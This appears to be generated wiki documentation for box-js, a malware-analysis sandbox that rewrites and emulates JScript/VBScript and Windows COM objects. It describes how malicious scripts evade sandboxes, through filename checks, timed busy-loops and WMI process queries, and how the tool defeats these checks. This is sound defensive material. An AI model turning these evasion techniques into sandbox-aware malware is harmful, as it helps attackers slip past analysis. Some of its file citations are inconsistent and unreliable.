```
*Sources: [loop_rewriter.js:3-174](), [patches/except_while_loop.js:1-73](), [patches/index_break_statement.js:1-212]()*

---

## 3. Equality and Script Checks (`equality_rewriter.js`)
Malware often queries `WScript.ScriptFullName` or `WScript.ScriptName` and checks if the result matches the expected filename to detect analysis environments. `equality_rewriter.js` intercepts binary equality expressions and forces checks against the faked script filename to evaluate to `true`.

### Implementation Details
`rewriteScriptCheck` examines `BinaryExpression` nodes for the `==` operator [equality_rewriter.js:7-15](). If either side compares against `'CURRENT_SCRIPT_IN_FAKED_DIR.js'`, it bypasses rewriting to prevent recursion [equality_rewriter.js:21-26](). Otherwise, it calls `patches/equality_op.js` to construct a ternary expression [equality_rewriter.js:30-34]().

| Original Expression | Rewritten AST Form |
| :--- | :--- |
| `a == b` | `((a) == "CURRENT_SCRIPT_IN_FAKED_DIR.js") || ((b) == "CURRENT_SCRIPT_IN_FAKED_DIR.js") ? true : a == b` |

*Sources: [equality_rewriter.js:1-39](), [patches/equality_op.js:1-51]()*

---

## 4. AST Template Modules (`patches/`)
The `patches/` directory contains modular AST template generators that wrap or transform specific language constructs to enable logging, exception safety, and advanced JScript syntax parsing.

### Summary of Patch Modules

| Module Name | Target Construct | Rewritten Form / Purpose | Source Citation |
| :--- | :--- | :--- | :--- |
| `patches/typeof.js` | `typeof foo` | Wraps in `try/catch`, checks for `.typeof` property on the target object. | [patches/typeof.js:1-113]() |
| `patches/catch.js` | `try {} catch(ex) {}` | Hoists `var ex;` and wraps inner catch clause to assign `ex = _ex`. | [patches/catch.js:1-67]() |
| `patches/eval.js` | `eval(...)` | Rewrites to `eval(rewrite(..., true))`. | [patches/eval.js:1-24]() |
| `patches/this.js` | `foo.bar(baz)` | Wraps member calls in an IIFE preserving `this`, logging `eval` calls via `logJS`. | [patches/this.js:1-117]() |
| `patches/nothis.js` | Function expressions | Intercepts function context and normalizes `this` bindings. | [patches/nothis.js:1-86]() |
| `patches/prototype.js` | `function foo.bar(baz) {}` | Rewrites member function declarations to `foo.bar = function(baz) {}`. | [patches/prototype.js:1-23]() |
| `patches/prototype-plugin.js` | Acorn Parser Extension | Extends Acorn parser to support JScript member function statements. | [patches/prototype-plugin.js:1-61]() |

*Sources: [patches/typeof.js:1-113](), [patches/catch.js:1-67](), [patches/eval.js:1-24](), [patches/this.js:1-117](), [patches/nothis.js:1-86](), [patches/prototype.js:1-23](), [patches/prototype-plugin.js:1-61]*

---

## 5. Engine Patches (`v8-patch.diff`)
Located within the patches directory, `v8-patch.diff` contains lower-level modifications to V8 or runtime behavior configurations required when running under specific legacy embedded environments.

*Sources: [patches/v8-patch.diff]()*

---

# Page: Runtime Patches: Date, Function and Prototypes

# Runtime Patches: Date, Function and Prototypes

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [appended-code.js](appended-code.js)
- [patch.js](patch.js)

</details>



## Purpose and Scope

The runtime patch layer of `box-js` is responsible for monkey-patching native JavaScript constructors, built-in prototypes, and global execution mechanisms prior to executing a malicious sample. Implemented primarily in `patch.js` and finalized by `appended-code.js`, this layer defeats common anti-analysis techniques such as busy-wait time checks, custom `Function` constructor evaluations, environment string signatures, and hidden embedded scripts.

---

## Date Object Manipulation and Anti-Sandbox Time-Travel

Malicious scripts frequently use `Date` checks or timed busy-loops to detect if they are running inside a fast-forwarded sandbox or debugger. `patch.js` intercepts the native `Date` object and time-related methods to simulate time passage predictably.

The global variable `_globalTimeOffset` tracks accumulated artificial time deltas `[patch.js:6]()`. When `WScript.sleep()` is invoked, it advances `_globalTimeOffset` rather than blocking execution asynchronously, enabling instant emulation of long sleep intervals `[patch.js:8-11]()`.

```mermaid
graph TD
    A["WScript.sleep(delay)"] --> B["_globalTimeOffset += delay"]
    C["Date.now()"] --> D["legacyDate.now() + _globalTimeOffset"]
    E["new Date()"] --> F["Proxy interceptor"]
    F --> G["_myOffset cached per instance"]
    G --> H["modifiedDate = legacyDate + _myOffset"]
    H --> I["Symbol.toPrimitive / toString / getTime"]
    
    classDef default fill:none,stroke:none;
```
*Figure 1: Date and Time-Travel Emulation Architecture*

The native `Date` constructor is wrapped in a JavaScript `Proxy` [patch.js:60-100] that assigns a per-instance `_myOffset` based on `_globalTimeOffset` upon first access, while continuously advancing the global offset to break anti-sandbox spin-loops `[patch.js:69-72]()`. Prototype methods like `getFullYear`, `getYear`, `toString`, and `toLocaleString` are overridden to return consistent, localized string structures (`UTC-0500`) and handle malformed argument exceptions gracefully `[patch.js:13-48]()`.

Sources: `[patch.js:1-110]()`

---

## Function Interception and Dynamic Code Rewriting

Malicious JScript samples often obfuscate payloads by constructing functions dynamically using the `Function` constructor or calling `.constructor()` on arbitrary function references. `patch.js` intercepts these mechanisms to ensure dynamically generated code passes through the `box-js` rewriting engine before execution.

```mermaid
graph TD
    A["DynamicCodeInvocation"] --> B["Function.prototype.constructor"]
    A --> C["global Function()"]
    B --> D["_CreateFunc(args)"]
    C --> D
    D --> E["Extract originalSource string"]
    E --> F["rewrite(originalSource)"]
    F --> G["logJS(source)"]
    G --> H["new _OriginalFnConstructor()"]

    classDef default fill:none,stroke:none;
```
*Figure 2: Dynamic Function Execution and Rewriting Pipeline*

The helper function `_CreateFunc` intercepts arguments passed to the constructor, extracts string or function sources, processes them via `rewrite()`, logs them to the analysis artifact pipeline using `logJS()`, and instantiates the function via the preserved `_OriginalFnConstructor` `[patch.js:131-166]()`. Additionally, `Function.prototype.toString()` is patched to emulate the exact formatting of Windows Script Host (WSH) native code wrappers while stripping newlines to evade obfuscation detectors `[patch.js:112-127]()`.

Sources: `[patch.js:112-173]()`

---

## Prototypes and Helper Extensions

To support common JScript and VBScript COM patterns mapped into JavaScript, `patch.js` extends native prototypes with utility helpers:

* **`String.prototype.xstrx`**: Decodes hexadecimal string representations into raw character strings `[patch.js:174-183]()`.
* **`Array.prototype.Count`**: Mimics collection length properties common in COM automation objects (e.g., VBScript collections) `[patch.js:108-110]()`.

Sources: `[patch.js:108-110](), [patch.js:174-183]()`

---

## Finalization via appended-code.js

Once the primary analysis script finishes executing, `appended-code.js` runs as a teardown step to inspect the global execution scope for leftover un-evaluated or dynamically assembled script strings.

```mermaid
graph TD
    A["appended-code.js Execution"] --> B["for varName in this"]
    B --> C["Check typeof varValue === string"]
    C --> D["vm.Script(varValue) validation"]
    D -- Valid --> E["logJS(varValue)"]
    D -- Invalid --> F["Ignore error"]

    classDef default fill:none,stroke:none;
```
*Figure 3: Global Scope Teardown and Script Extraction*

The script iterates over all properties attached to the global scope `this` `[appended-code.js:5-6]()`. If a property value is a string `[appended-code.js:7]`, it attempts to compile it using Node's `vm.Script` `[appended-code.js:10]`. If valid JavaScript syntax is detected, it logs the extracted code snippet via `logJS()` for artifact generation `[appended-code.js:11]`, assisting analysts in recovering dropped or unpacked payloads.

Sources: `[appended-code.js:1-17]()`

---

# Page: Emulation Layer

# Emulation Layer

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [emulator/FileSystemObject.js](emulator/FileSystemObject.js)
- [emulator/WMI.js](emulator/WMI.js)
- [emulator/WScriptShell.js](emulator/WScriptShell.js)

</details>



The emulation layer (`emulator/`) provides stubbed implementations of Windows COM/ActiveX automation objects, scripting hosts, and system APIs required by malicious JScript and VBScript samples. Because malware frequently probes the host environment for security products, sandbox artifacts, or specific OS versions, `box-js` simulates a realistic Windows environment using custom JavaScript classes combined with JavaScript `Proxy` objects (`lib.proxify`) to handle arbitrary or undocumented property accesses gracefully.

For details on individual emulation domains, refer to the child pages:
- [WScript Host Emulation](#3.1)
- [File System, Streams and Fake Files](#3.2)
- [WMI and System Reconnaissance](#3.3)
- [Network and Document Objects](#3.4)
- [JScript Collections and Helpers](#3.5)

```mermaid
title "System Component Mapping to Code Entities"
graph TD
  WSH["Windows Script Host Shell"] --> WScriptShell["emulator/WScriptShell.js"]
  FSO["File System Object"] --> FileSystemObject["emulator/FileSystemObject.js"]
  WMI["Windows Management Instrumentation"] --> WMIJs["emulator/WMI.js"]
  Streams["Text & Binary Streams"] --> TextStream["emulator/TextStream.js"]

  subgraph "Natural Language Space"
    WSH
    FSO
    WMI
    Streams
  end

  subgraph "Code Entity Space"
    WScriptShell
    FileSystemObject
    WMIJs
    TextStream
  end
```
Sources: `emulator/WScriptShell.js:1-7`, `emulator/FileSystemObject.js:1-6`, `emulator/WMI.js:1-11`

---

## 3.1 WScript Host Emulation

The WScript host environment is emulated primarily through `WScriptShell`, which manages environment variables, simulated registry hives, process execution (`run`, `exec`), shortcut generation, and UI popups. It also provides wrapper objects for network identification (`WScriptNetwork`) and script control engines (`ScriptControl`).

For complete implementation details, see [WScript Host Emulation](#3.1).

Sources: `emulator/WScriptShell.js:5-124`

---

## 3.2 File System, Streams and Fake Files

File system interaction is modeled through `FileSystemObject` (`FSO`), `Folder`, `File`, and `Drive` classes. File input/output relies on `TextStream` and binary stream interfaces like `ADODBStream`, allowing samples to read, write, and manipulate local files inside the sandbox. These components interface with fake file definitions to simulate realistic filesystem trees.

For complete implementation details, see [File System, Streams and Fake Files](#3.2).

Sources: `emulator/FileSystemObject.js:6-120`

---

## 3.3 WMI and System Reconnaissance

Windows Management Instrumentation (WMI) is handled by `WMI.js`, which intercepts `GetObject("winmgmts:")` calls and parses WQL queries. It evaluates queries against mock relational tables representing system hardware, operating system parameters, and running processes loaded from static configuration assets such as `processes.json`.

For complete implementation details, see [WMI and System Reconnaissance](#3.3).

Sources: `emulator/WMI.js:1-11`

---

## 3.4 Network and Document Objects

Malware frequently leverages HTTP clients or automation applications to download payloads or interact with installed software. The emulation layer stubs `XMLHTTP` and `WinHttpRequest` components, alongside automation clients like `InternetExplorerApplication`, `ShellApplication`, and document processors.

For complete implementation details, see [Network and Document Objects](#3.4).

Sources: `emulator/WScriptShell.js:104-124`

---

## 3.5 JScript Collections and Helpers

Various native COM collections and helper utilities frequently utilized in legacy Windows scripting—such as `Dictionary`, `Enumerator`, `ArrayList`, `BinaryFormatter`, and database connection shims (`ADODBRecordSet`/`Connection`)—are implemented as native JavaScript shims to prevent runtime reference errors during sample execution.

For complete implementation details, see [JScript Collections and Helpers](#3.5).

Sources: `emulator/FileSystemObject.js:1-10`

---

```mermaid
title "ActiveX Object Invocation and Proxification Flow"
graph TD
  Init["Script calls new ActiveXObject"] --> Factory["ActiveXObject Factory Lookup"]
  Factory --> Resolve["Match CLSID or ProgID"]
  Resolve --> Proxify["lib.proxify() wraps Emulated Class"]
  Proxify --> Runtime["Emulated Methods executed e.g. WScriptShell.run()"]

  subgraph "Execution Pipeline"
    Init
    Factory
    Resolve
    Proxify
    Runtime
  end
```
Sources: `emulator/WScriptShell.js:104-107`, `emulator/FileSystemObject.js:121-138`

---

# Page: WScript Host Emulation

# WScript Host Emulation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [emulator/MSScriptControlScriptControl.js](emulator/MSScriptControlScriptControl.js)
- [emulator/ScriptControl.js](emulator/ScriptControl.js)
- [emulator/WScriptNetwork.js](emulator/WScriptNetwork.js)
- [emulator/WScriptShell.js](emulator/WScriptShell.js)

</details>



## Purpose and Scope
This page details the implementation of WScript host emulation within `box-js`, covering Windows Script Host (WSH) automation components found in malicious JScript and VBScript samples. Specifically, this covers `WScriptShell` (`emulator/WScriptShell.js` [emulator/WScriptShell.js:1-205]()), `WScriptNetwork` (`emulator/WScriptNetwork.js` [emulator/WScriptNetwork.js:1-40]()), and `ScriptControl` / `MSScriptControl.ScriptControl` wrappers (`emulator/ScriptControl.js` [emulator/ScriptControl.js:1-13](), `emulator/MSScriptControlScriptControl.js` [emulator/MSScriptControlScriptControl.js:1-15]()). These classes mimic Windows system objects to capture environment interrogation, registry modifications, process execution, network share mappings, and dynamic code evaluation.

---

## 1. WScript.Shell Emulation (`WScriptShell`)

The `WScriptShell` class (`emulator/WScriptShell.js`) emulates the standard `WScript.Shell` COM component. It manages environment variables, resolves registry keys via an in-memory database (`system-registry`), executes child processes, handles shortcuts, and expands environment strings.

### Environment Variables and Special Folders
`WScriptShell` defines a default set of environment variables simulating either Windows XP or modern Windows environments depending on the `argv["windows-xp"]` flag [emulator/WScriptShell.js:14-32](). 

- **`environment(x)`**: Intercepts queries for `system`, `process`, or `user` environment spaces [emulator/WScriptShell.js:43-56](). It allows scripts to read variables via `_envVarLookup` and dynamically assign variables via `rvalAssign`, which logs environment updates using `lib.logEnvVar` [emulator/WScriptShell.js:51-54]().
- **`expandenvironmentstrings(path)`**: Resolves `%VARIABLE%` patterns in paths using regular expressions, logging an IOC via `lib.logIOC` whenever an environment variable is accessed [emulator/WScriptShell.js:86-102]().

### Process Execution (`run` and `exec`)
- **`run(cmd)`**: Executes a shell command by forwarding the string to `lib.runShellCommand(cmd)` and returning `0` [emulator/WScriptShell.js:104-107]().
- **`exec(cmd)`**: Runs a shell command and returns an emulated process object wrapped with `lib.noCasePropObj` [emulator/WScriptShell.js:109-124](). It includes properties like `ExitCode`, `ProcessID`, `Status`, `StdErr`, `StdIn` (with `writeline` logging via `lib.logIOC`), and `StdOut` yielding a `TextStream` instance [emulator/WScriptShell.js:111-122]().

### Registry Emulation (`regread` and `regwrite`)
The emulator loads the `system-registry` package into `this._reg_entries`, injecting `HKEY_CURRENT_USER` defaults if absent [emulator/WScriptShell.js:126-132]().
- **`normalizeRegKey(key)`**: Expands root key acronyms (`HKLM`, `HKCR`, `HKU`, `HKCU`, `HKCC`) to their full paths and lowercases them [emulator/WScriptShell.js:135-143]().
- **`_resolveRegKey(inKey)`**: Traverses the hierarchical registry object tree segment by segment [emulator/WScriptShell.js:146-171](). If a key is missing and `argv["fake-reg-read"]` is enabled, it returns a stub value (`"FAKE_REG_VALUE"`); otherwise, it returns `undefined` or throws [emulator/WScriptShell.js:164-167, 186]().
- **`regread(key)`**: Logs a `RegRead` IOC and resolves the key value [emulator/WScriptShell.js:173-188]().
- **`regwrite(key, value, type)`**: Logs a `RegWrite` IOC, traverses the registry structure, creates missing intermediate keys if required, and records the modification [emulator/WScriptShell.js:190-205]().

```mermaid
graph TD
    A["Script Call: WScript.Shell"] --> B{"Method Called"}
    B -->|Environment| C[WScriptShell.environment]
    B -->|Expand Strings| D[WScriptShell.expandenvironmentstrings]
    B -->|Process Run| E[WScriptShell.run / exec]
    B -->|Registry Read/Write| F[WScriptShell.regread / regwrite]
    
    C -->|Lookup Var| G["emulator/WScriptShell.js: _envVarLookup"]
    D -->|Regex Replace| H["emulator/WScriptShell.js: vars table"]
    E -->|Command Dispatch| I["lib.js: runShellCommand"]
    F -->|Traversal| J["emulator/WScriptShell.js: _resolveRegKey"]
    
    J -->|Query system-registry| K["system-registry package"]

    classDef default fill:#fff,stroke:#333,stroke-width:2px;
```
*Sources: [emulator/WScriptShell.js:1-205]*

---

## 2. Network and Domain Emulation (`WScriptNetwork`)

The `WScriptNetwork` class (`emulator/WScriptNetwork.js`) emulates the `WScript.Network` COM object, exposing machine names, user domains, printer connections, and drive mappings.

### Key Attributes and Methods
- **`computername` / `username`**: Returns hardcoded string identifiers (`"COMPUTER_NAME"`, `"harvey_danger"`) [emulator/WScriptNetwork.js:22, 27]().
- **`userdomain`**: Reflects the domain specified via the `--fake-domain` command-line argument, defaulting to an empty string [emulator/WScriptNetwork.js:4-7, 26]().
- **`mapnetworkdrive(letter, path)`**: Logs an informational message and records a URL IOC representing the mapped network share via `lib.logUrl` [emulator/WScriptNetwork.js:28-31]().
- **`enumnetworkdrives()`**: Returns a `DriveInfo` collection object containing mounted drive letters (`D:`, `E:`, `F:`) [emulator/WScriptNetwork.js:9-19, 35-37]().

The constructor is wrapped with `lib.proxify(WScriptNetwork, "WScriptNetwork")` to catch dynamic or unhandled property lookups [emulator/WScriptNetwork.js:40]().

```mermaid
graph TD
    A["Script: WScript.Network"] --> B["emulator/WScriptNetwork.js: WScriptNetwork"]
    B --> C["computername / username"]
    B --> D["userdomain (argv[fake-domain])"]
    B --> E["mapnetworkdrive"]
    B --> F["enumnetworkdrives"]
    
    E -->|Log URL| G["lib.js: logUrl"]
    F -->|Return Collection| H["DriveInfo Class"]

    classDef default fill:#fff,stroke:#333,stroke-width:2px;
```
*Sources: [emulator/WScriptNetwork.js:1-41]*

---

## 3. Dynamic Code Evaluation and Script Control (`ScriptControl` & `MSScriptControl`)

Malicious scripts frequently use Microsoft Script Control objects to execute obfuscated or dynamically constructed payloads. `box-js` provides two distinct wrappers to intercept these operations.

### `ScriptControl` (`emulator/ScriptControl.js`)
- **`addobject()`**: Stubbed method for registering host objects [emulator/WScriptControl.js:7]().
- **`addcode(code)`**: Captures dynamic code chunks passed to the control, generating a UUID and registering them as analysis snippets via `lib.logSnippet` [emulator/WScriptControl.js:8-10]().
- Wrapped with `lib.proxify(ScriptControl, "ScriptControl")` [emulator/WScriptControl.js:13]().

### `MSScriptControl.ScriptControl` (`emulator/MSScriptControlScriptControl.js`)
- **`Language` / `Timeout`**: Properties tracking the target execution engine language and timeout thresholds [emulator/WScriptControl.js:5-6]().
- **`addcode(code)`**: Intercepts code submission, logs an informational message, and records a `DynamicCode` IOC using `lib.logIOC` [emulator/WScriptControl.js:8-12]().
- Wrapped with `lib.proxify(ScriptControl, "MSScriptControl.ScriptControl")` [emulator/MSScriptControl.js:15]().

```mermaid
graph TD
    A["Script: ActiveXObject MSScriptControl.ScriptControl"] --> B["emulator/MSScriptControlScriptControl.js: ScriptControl"]
    B --> C["addcode(code)"]
    C -->|Log Event| D["lib.js: info"]
    C -->|Record IOC| E["lib.js: logIOC (DynamicCode)"]

    F["Script: ActiveXObject ScriptControl"] --> G["emulator/ScriptControl.js: ScriptControl"]
    G --> H["addcode(code)"]
    H -->|Generate UUID| I["lib.js: getUUID"]
    H -->|Store Snippet| J["lib.js: logSnippet"]

    classDef default fill:#fff,stroke:#333,stroke-width:2px;
```
*Sources: [emulator/ScriptControl.js:1-13](), [emulator/MSScriptControlScriptControl.js:1-16]*

---

# Page: File System, Streams and Fake Files

# File System, Streams and Fake Files

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [emulator/ADODBStream.js](emulator/ADODBStream.js)
- [emulator/Base64Transform.js](emulator/Base64Transform.js)
- [emulator/FakeFileInfo.json](emulator/FakeFileInfo.json)
- [emulator/FakeFiles.js](emulator/FakeFiles.js)
- [emulator/FileSystemObject.js](emulator/FileSystemObject.js)
- [emulator/MemoryStream.js](emulator/MemoryStream.js)
- [emulator/TextStream.js](emulator/TextStream.js)

</details>



## Purpose and Scope
This section details how `box-js` emulates the Windows Scripting Host (WSH) file system architecture, COM stream interfaces, security transform classes, and static asset fallback mechanisms. Malicious JScript and VBScript samples frequently interact with the filesystem to drop payloads, read/write configuration files, or transform encoded strings (such as base64-encoded binaries or payloads). The emulation layer implements stubbed versions of `FileSystemObject`, `TextStream`, `ADODBStream`, `MemoryStream`, `Base64Transform`, and a static file provisioner (`FakeFiles.js`) backed by `FakeFileInfo.json`.

---

## 1. FileSystemObject and Windows Path Emulation

The `FileSystemObject` module (`emulator/FileSystemObject.js`) provides a comprehensive emulation of the `Scripting.FileSystemObject` COM component, along with helper classes for drives, folders, and files.

### Key Classes and Data Structures
* **`FileSystemObject()`**: Manages paths, folder/file creation, copy operations, and existence checks. Methods such as `fileexists` and `folderexists` inspect flags like `--no-file-exists` or `--limit-file-checks` to prevent infinite loops common in malformed or obfuscated malware loops [emulator/FileSystemObject.js:154-201]().
* **`File` & `ProxiedFile`**: Emulates individual files created by scripts. It registers resource writing via `lib.writeFile` and logs IOCs via `lib.logResource` and `lib.logIOC` [emulator/FileSystemObject.js:95-138]().
* **`Folder` & `ProxiedFolder`**: Represents directories with preset attributes, modification dates, and stubbed subfolders generated via `makeFakeSubfolders` [emulator/FileSystemObject.js:58-93]().
* **`Drive` & `ProxiedDrive`**: Emulates fixed NTFS drives with default space and serial number properties [emulator/FileSystemObject.js:140-152]().

```mermaid
graph TD
    subcode ["Code Entity Space"]
        FSO["FileSystemObject()"] --> DRV["ProxiedDrive()"]
        FSO --> CREATED_FILE["ProxiedFile()"]
        FSO --> CREATED_FOLDER["ProxiedFolder()"]
        CREATED_FOLDER --> SUB["makeFakeSubfolders()"]
        CREATED_FILE --> PTS["ProxiedTextStream()"]
    end

    Sources: [emulator/FileSystemObject.js:58-201]()
```

Sources: [emulator/FileSystemObject.js:58-201]()

---

## 2. Stream Interfaces (`TextStream`, `ADODBStream`, and `MemoryStream`)

Files and streams are frequently used by malicious scripts to read chunks of text or write binary payloads onto disk. `box-js` provides multiple stream implementations to handle these operations.

### TextStream Implementation
Two implementations of text streams exist:
1. **`TextStream` in `emulator/FileSystemObject.js`**: Integrates tightly with `FileSystemObject`, maintaining an internal buffer split by lines (`bufferarray`), tracking `atendofstream`, and supporting reading (`readline`, `readall`) and writing (`write`, `writeline`) which persist changes back via `lib.writeFile` [emulator/FileSystemObject.js:6-38](). Proxied via `ProxiedTextStream` for case-insensitive method calls [emulator/FileSystemObject.js:40-56]().
2. **`TextStream` in `emulator/TextStream.js`**: A class-based standalone text stream implementation that manages character pointer position (`pos`) and throws termination kills via `lib.kill` for unimplemented properties like `AtEndOfLine`, `Column`, `Line`, and methods like `Close()` and `Read()` [emulator/TextStream.js:3-50]().

### ADODB.Stream (`ADODBStream.js`)
The `ADODBStream` class (`emulator/ADODBStream.js`) emulates `ADODB.Stream`, heavily utilized by scripts to load/save files and manipulate character sets using `iconv-lite`:
* **`savetofile(filename)`**: Writes the stream's buffer to disk and logs an IOC and resource [emulator/ADODBStream.js:35-40]().
* **`writetext(text)` / `write(text)`**: Encodes text using `this.charset` if specified, otherwise assigns raw text [emulator/ADODBStream.js:45-51]().
* **`loadfromfile(filename)`**: Reads a file from disk and decodes it using `iconv-lite` based on `this.charset` [emulator/ADODBStream.js:52-57]().

### MemoryStream (`MemoryStream.js`)
The `MemoryStream` class (`emulator/MemoryStream.js`) emulates `System.IO.MemoryStream`:
* **`write(data)`**: Allocates a buffer, converts data to base64, logs an IOC (`System.IO.MemoryStream`), and stores data internally [emulator/MemoryStream.js:3-17]().

```mermaid
graph TD
    subcode ["Code Entity Space"]
        ADODB["ADODBStream()"] -->|iconv-lite| CHARSET["charset encoding"]
        ADODB --> SAVE["savetofile()"]
        FSO_TS["TextStream()"] -->|FileSystemObject| BUF["buffer array & logging"]
        MEM["MemoryStream()"] -->|Buffer.alloc| B64["base64 logging"]
    end

    Sources: [emulator/FileSystemObject.js:6-56](), [emulator/ADODBStream.js:30-88](), [emulator/MemoryStream.js:3-17]()
```

Sources: [emulator/FileSystemObject.js:6-56](), [emulator/ADODBStream.js:30-88](), [emulator/MemoryStream.js:3-17]()

---

## 3. Encodings and Transforms (`Base64Transform`)

Malicious scripts frequently employ .NET security transforms to decode payloads inline. The `Base64Transform` module (`emulator/Base64Transform.js`) emulates `System.Security.Cryptography.FromBase64Transform`:
* **`transformfinalblock(bytes, start, count)`**: Slices the byte array chunk, converts the bytes to a binary string, decodes it from base64 using `Buffer.from(str, 'base64')`, and returns the decoded binary payload string [emulator/Base64Transform.js:3-24]().

Sources: [emulator/Base64Transform.js:3-24]()

---

## 4. Fake Files and Static File Provisioning (`FakeFiles.js` & `FakeFileInfo.json`)

When samples query standard system files or diagnostic XML files (e.g., during reconnaissance or environment fingerprinting), `box-js` provides static fallback data.

* **`FakeFiles.js`**: Exposes `ReadFakeFileContents(fname)` [emulator/FakeFiles.js:7-20](). It first attempts to read the requested file path synchronously from the real file system using `fs.readFileSync` [emulator/FakeFiles.js:10-14](). If the file does not exist on disk, it falls back to looking up `fname` in `FakeFileInfo.json` [emulator/FakeFiles.js:16-17]().
* **`FakeFileInfo.json`**: Contains pre-populated configuration XML contents for Windows paths such as printer diagnostics and media player configurations (`C:\Windows\diagnostics\index\...`) [emulator/FakeFileInfo.json:1-4]().

```mermaid
graph TD
    subcode ["Code Entity Space"]
        RFF["ReadFakeFileContents(fname)"] -->|fs.readFileSync| REAL["Real File System"]
        RFF -->|Fallback| FFI["FakeFileInfo.json"]
        FFI --> XML["Diagnostic XML Configurations"]
    end

    Sources: [emulator/FakeFileInfo.json:1-4](), [emulator/FakeFiles.js:7-20]()
```

Sources: [emulator/FakeFileInfo.json:1-4](), [emulator/FakeFiles.js:7-20]()

---

# Page: WMI and System Reconnaissance

# WMI and System Reconnaissance

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [emulator/ADODBConnection.js](emulator/ADODBConnection.js)
- [emulator/ADODBRecordSet.js](emulator/ADODBRecordSet.js)
- [emulator/Enumerator.js](emulator/Enumerator.js)
- [emulator/ScheduleService.js](emulator/ScheduleService.js)
- [emulator/WBEMScriptingSWBEMLocator.js](emulator/WBEMScriptingSWBEMLocator.js)
- [emulator/WBEMScriptingSWbemDateTime.js](emulator/WBEMScriptingSWbemDateTime.js)
- [emulator/WBEMScriptingSWbemNamedValueSet.js](emulator/WBEMScriptingSWbemNamedValueSet.js)
- [emulator/WMI.js](emulator/WMI.js)
- [emulator/processes.json](emulator/processes.json)
- [integrations/export/export.js](integrations/export/export.js)
- [tools/makeProcList.js](tools/makeProcList.js)

</details>



This page details the emulation of Windows Management Instrumentation (WMI), WBEM scripting components, and system reconnaissance interfaces within `box-js`. Malicious JScript and VBScript frequently query WMI (`Win32_Process`, `Win32_ComputerSystem`, `Win32_OperatingSystem`) and enumerate scheduled tasks or system parameters to perform sandbox detection or environment profiling. The emulation layer intercepts these queries and returns robust, realistic mock data.

---

## WMI Tables and Mock Data (`WMI.js`)

The core WMI emulation resides in `emulator/WMI.js` [emulator/WMI.js:1-168](). It exports a structured database of tables (`tables`) representing common WMI classes queried by scripts. 

Key design characteristics of `emulator/WMI.js`:
- **Lowercase Field Normalization**: All fields within mock table records **must** be in lowercase to ensure case-insensitive matching when scripts request property lookups [emulator/WMI.js:8-8]().
- **Process Integration**: The `Win32_Process` table is dynamically loaded from `emulator/processes.json` [emulator/WMI.js:9-10]().
- **Dynamic System Attributes**: Certain attributes, such as logical disk space (`freeSpace`, `diskSize`), are randomized or programmatically calculated at runtime to simulate a live host environment [emulator/WMI.js:5-7]().

```mermaid
graph TD
    subgraph "NaturalLanguageSpace"
        A["WMIObjectGetObjectRequest"]
        B["WQLQueryExecution"]
        C["LogicalDiskQuery"]
    end
    subgraph "CodeEntitySpace"
        D["emulator/WMI.js"]
        E["tables['win32_logicaldisk']"]
        F["processes.json"]
    end
    A --> D
    B --> D
    C --> E
    D --> F
```
*Sources: [emulator/WMI.js:1-20](), [emulator/processes.json:1-10]*

---

## Process Reconnaissance (`processes.json` and `tools/makeProcList.js`)

Malware often queries `Win32_Process` to check for security analysis tools, debuggers, or standard system background processes (e.g., `explorer.exe`, `csrss.exe`). 

- **`emulator/processes.json`**: Contains thousands of lines of serialized WMI process objects representing a typical Windows enterprise environment [emulator/processes.json:1-209](). Each object includes detailed metadata such as `handle`, `processid`, `executablepath`, `commandline`, `workingetsize`, and `threadcount`.
- **`tools/makeProcList.js`**: A utility script used to convert raw PowerShell WMI export output (`gwmi -Query "SELECT * FROM Win32_Process"`) into the formatted JSON array consumed by `emulator/WMI.js` [tools/makeProcList.js:1-24]().

```mermaid
graph TD
    subgraph "NaturalLanguageSpace"
        A["PowerShellWMIExportOutput"]
        B["MalwareProcessEnumeration"]
    end
    subgraph "CodeEntitySpace"
        C["tools/makeProcList.js"]
        D["emulator/processes.json"]
        E["emulator/WMI.js"]
    end
    A --> C
    C --> D
    D --> E
    B --> E
```
*Sources: [emulator/WMI.js:8-10](), [emulator/processes.json:1-10](), [tools/makeProcList.js:1-25]*

---

## WBEM Scripting Objects

To support legacy WMI automation scripts utilizing `WBEMScripting.SWbemLocator`, `emulator/WBEMScriptingSWBEMLocator.js` [emulator/WBEMScriptingSWBEMLocator.js:1-155]() implements locator and service proxies.

### Key Components

| Component | File Path | Role |
| :--- | :--- | :--- |
| `VirtualWBEMLocator` | `emulator/WBEMScriptingSWBEMLocator.js` [emulator/WBEMScriptingSWBEMLocator.js:147-153]() | Emulates `ConnectServer` to establish WMI service handles [emulator/WBEMScriptingSWBEMLocator.js:147-153](). |
| `VirtualSWBEMServices` | `emulator/WBEMScriptingSWBEMLocator.js` [emulator/WBEMScriptingSWBEMLocator.js:113-145]() | Implements `InstancesOf` and `ExecQuery` to handle WQL queries (`Win32_OperatingSystem`, `Win32_Processor`, `Win32_ComputerSystem`) [emulator/WBEMScriptingSWBEMLocator.js:113-145](). |
| `SWbemDateTime` | `emulator/WBEMScriptingSWbemDateTime.js` [emulator/WBEMScriptingSWbemDateTime.js:3-12]() | Emulates DMTF date-time string conversion (`GetVarDate`) [emulator/WBEMScriptingSWbemDateTime.js:3-12](). |
| `SWbemNamedValueSet` | `emulator/WBEMScriptingSWbemNamedValueSet.js` [emulator/WBEMScriptingSWbemNamedValueSet.js:3-9]() | Provides context parameter collection stubs (`Add`) [emulator/WBEMScriptingSWbemNamedValueSet.js:3-9](). |

Language localization options (such as `--fake-language`) are parsed within `emulator/WBEMScriptingSWBEMLocator.js` to return specific OS language codes (e.g., English `1033`, Spanish `2058`, Portuguese `1046`) when queried via `Win32_OperatingSystem.OSLanguage` [emulator/WBEMScriptingSWBEMLocator.js:5-22,77-80]().

*Sources: [emulator/WBEMScriptingSWBEMLocator.js:1-155](), [emulator/WBEMScriptingSWbemDateTime.js:1-14](), [emulator/WBEMScriptingSWbemNamedValueSet.js:1-12]*

---

## Task Scheduler Emulation (`ScheduleService.js`)

Malicious scripts frequently leverage the Windows Task Scheduler (`Schedule.Service`) to establish persistence or schedule delayed execution of payloads.

`emulator/ScheduleService.js` mocks the COM automation interfaces for task management:
- **`ScheduleService`**: Connects to the task scheduler and retrieves root folder objects via `GetFolder()` [emulator/ScheduleService.js:93-112]().
